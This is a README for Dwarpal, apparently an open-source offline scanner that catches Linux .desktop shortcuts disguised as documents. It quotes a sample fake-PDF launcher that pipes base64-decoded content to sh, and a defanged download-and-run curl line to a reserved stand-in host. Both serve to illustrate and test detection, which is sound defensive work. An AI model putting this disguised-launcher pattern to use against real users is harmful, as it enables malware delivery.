![Dwarpal. Know it before you open it.](docs/banner.png)

# Dwarpal (द्वारपाल)

[![tests](https://github.com/vaibhavjoshi00110-bit/dwarpal/actions/workflows/test.yml/badge.svg)](https://github.com/vaibhavjoshi00110-bit/dwarpal/actions/workflows/test.yml)
![Python 3.9 or newer](docs/badge-python.svg)
![Works offline](docs/badge-offline.svg)
[![Licence: GPL-3.0-or-later](docs/badge-licence.svg)](LICENSE)

**Dwarpal is an offline gatekeeper for Linux desktops.** It reads a file before you
open it, tells you what the file really does, and never runs it.

![Dwarpal blocks a fake PDF, then stops one that arrives in Downloads](docs/demo.gif)

[Watch the film](#film) · [Quick start](#quick-start) · [Examples](#examples-to-try) · [How it decides](#how-it-decides) · [Test results](#test-results) · [Full guide](docs/GUIDE.md)

## The problem

On Linux, a shortcut (a `.desktop` file) can carry any name and any icon. So a
file can look like `Meeting_Notice.pdf` and really be this:

```ini
[Desktop Entry]
Name=Meeting_Notice.pdf
Icon=application-pdf
Exec=bash -c "echo Y3VybCAtcyBodHRw... | base64 -d | sh"
```

The `Exec` line downloads a script and runs it. Attackers have
[used this trick in real attacks](https://thehackernews.com/2025/10/apt36-targets-indian-government-with.html).

## What it does

| Feature | What you get |
| --- | --- |
| **File check** | Finds shortcuts that pretend to be documents, also inside zip and tar archives |
| **Hidden commands** | Unwraps base64, hex, gzip and other layers without running anything |
| **Trained model** | Notices commands that look unlike any normal shortcut |
| **Live protection** | Watches Downloads and Desktop, and moves dangerous files aside |
| **USB gate** | Copies only permitted documents and seals a log of every transfer |
| **Startup audit** | Lists what starts by itself on a computer or a mounted disk |
| **Clear reasons** | Explains every decision in English and Hindi, with MITRE ATT&CK references |

Everything runs on your own computer. Dwarpal is one small file and needs only Python.

## Film

[![Scenes from the Dwarpal film. Click to watch it with sound](docs/film.gif)](https://cdn.jsdelivr.net/gh/vaibhavjoshi00110-bit/dwarpal@main/docs/dwarpal-film.mp4)

[Watch the full film with sound](https://cdn.jsdelivr.net/gh/vaibhavjoshi00110-bit/dwarpal@main/docs/dwarpal-film.mp4) (82 seconds), or [download it](https://github.com/vaibhavjoshi00110-bit/dwarpal/raw/main/docs/dwarpal-film.mp4). Some scenes are dramatised.

## Quick start

You need Linux and Python 3.9 or newer.

```
git clone https://github.com/vaibhavjoshi00110-bit/dwarpal
cd dwarpal
python3 dwarpal.pyz scan examples --outside
```

Turn on live protection:

```
python3 dwarpal.pyz setup            # watches Downloads and Desktop, now and at every login
python3 dwarpal.pyz held             # what was stopped?
python3 dwarpal.pyz restore ID       # put a file back
python3 dwarpal.pyz setup --remove   # turn it off
```

It works for your own user account and needs no administrator rights. Dangerous
files are moved to `~/dwarpal/held`. Doubtful files stay in place and you get a warning.

On Windows or a phone? The [step-by-step guide](docs/GUIDE.md) covers both.

## Examples to try

The `examples/` folder has one shortcut for each answer. They are harmless:
`files.example` is a reserved name that leads nowhere.

| File | Answer | Why |
| --- | --- | --- |
| `Meeting_Notice.pdf.desktop` | **BLOCK**, 100 | Pretends to be a PDF, hides a command, downloads and runs a script |
| `Office_Notice.desktop` | **REVIEW**, 30 | Opens a web address instead of an installed program |
| `Firefox.desktop` | **ALLOW**, 0 | Only starts Firefox |

What Dwarpal says about the first one:

```
BLOCK  100  'examples/Meeting_Notice.pdf.desktop'  [launcher]
        +40 T1036.007  The file is a program shortcut but its name pretends to be a document.
             found in surface: 'Meeting_Notice.pdf'
        +35 T1027.010  A readable command was found hidden under one or more encodings.
             found in base64: 'curl -s hxxp://files[.]example/a.sh | sh'
        +35 T1204.002  It downloads something and then runs it.
             found in base64: '| sh'
        ...
```

Add `--hindi` for the same reasons in Hindi.

## How it decides

![Five checks lead to ALLOW, REVIEW or BLOCK](docs/how-it-decides.png)

1. **Real type.** Works out what the file is from its content, not its name.
2. **Unwrap.** Undoes hiding tricks without running anything: base64, base32, hex,
   octal, ASCII85, gzip, bzip2, xz, zlib, reversal, rot13 and split variables.
3. **31 rules.** Each rule has a weight and a MITRE ATT&CK reference. The rules read
   the visible text and every hidden layer.
4. **Trained model.** A small language model measures how unusual the command is. It
   learned from 4,892 normal shortcuts and never saw an attack. Firefox scores 3 bits,
   the fake PDF scores 101, and the limit is 40.
5. **Plain check.** For a file from outside: does this shortcut do anything more than
   start an installed program? If so, it is reported.

The weights are added up. 60 or more is BLOCK, 30 or more is REVIEW. A file that
cannot be opened is REVIEW, never ALLOW.

## Test results

All attacks in these tests are simulated. Each round used new tricks, and the misses
showed what to fix next.

| Round | Version tested | Caught |
| --- | --- | --- |
| 1 | 0.1 | 15 of 24 |
| 2 | 0.2 | 12 of 24 |
| 3 | 0.2, with the plain check | 15 of 22 |
| 4 | 0.3, with the trained model | **21 of 24** |

What each layer adds in round 4:

| Layers used | Caught |
| --- | --- |
| Rules only | 4 of 24 |
| Rules and model | 13 of 24 |
| All checks | 21 of 24 |

On 1,531 real shortcuts that were not used in training, all checks together warned
on 40, about 3 in 100. The recorded output is in `results/`, including the failures.
Its file names start at round 2, because round 1 there was the development set.

Run the 48 automatic tests yourself:

```
pip install pytest
python3 -m pytest
```

## All commands

| Command | Use |
| --- | --- |
| `scan PATH --outside` | Check files, folders and archives that came from outside |
| `scan PATH --html report.html` | Save a report for the browser |
| `scan PATH --stix share.json` | Save findings in the STIX 2.1 sharing format |
| `setup`, `setup --remove` | Turn live protection on or off |
| `watch` | Run live protection in this terminal |
| `held`, `restore ID` | See stopped files, or put one back |
| `audit` | Check what starts by itself |
| `audit --root /mnt/disk` | The same, on a mounted disk |
| `gate SOURCE DEST --held DIR --log FILE --key FILE` | Copy only permitted documents and log each one |
| `verify-log FILE --key FILE` | Check that the log was not changed |

Write `python3 dwarpal.pyz` before each one. Exit codes: 0 nothing found, 1 needs a
manual check, 2 dangerous.

`gate` lets only PDFs, images, text, macro-free Office files and archives of those
cross. Programs, scripts and shortcuts are always held. Keep the key away from the
gate machine's normal user account.

## What is in this repository

```
dwarpal.pyz        the whole tool in one file, ready to run
dwarpal/           source code
  engine.py          scores a file and gives the answer
  decode.py          unwraps hidden layers
  desktop.py         reads shortcuts the way a desktop does
  rules.py           the 31 rules
  model.py           the trained model (its data is in model.json)
  plain.py           the plain check
  watch.py           live protection
  gate.py, ledger.py the USB gate and its sealed log
  persist.py         the startup audit
  report.py          HTML and STIX reports
examples/          one shortcut for each answer
tests/             automatic tests
evaluation/        scripts that measure Dwarpal and train the model
results/           recorded output of every round
docs/              guide, pictures and film
```

## Limits

- New tricks will get past it. Anyone can read the rules and design around them.
- "No threat found" does not mean safe. A plain Linux program is identified, not analysed.
- PDF and Office checks are shallow. Exploits inside a document are not detected.
- Custom encryption is reported, not decoded.

## Help improve it

Found a trick that gets past Dwarpal, or a good file that it stops? Open an issue
with the shortcut's text. Replace real web addresses with `files.example` first.

## Licence

Code: GPL-3.0-or-later, see [LICENSE](LICENSE).
Film footage: Intel IoT DevKit (CC BY 4.0, edited). Film imagery: NASA, USDA NAIP.
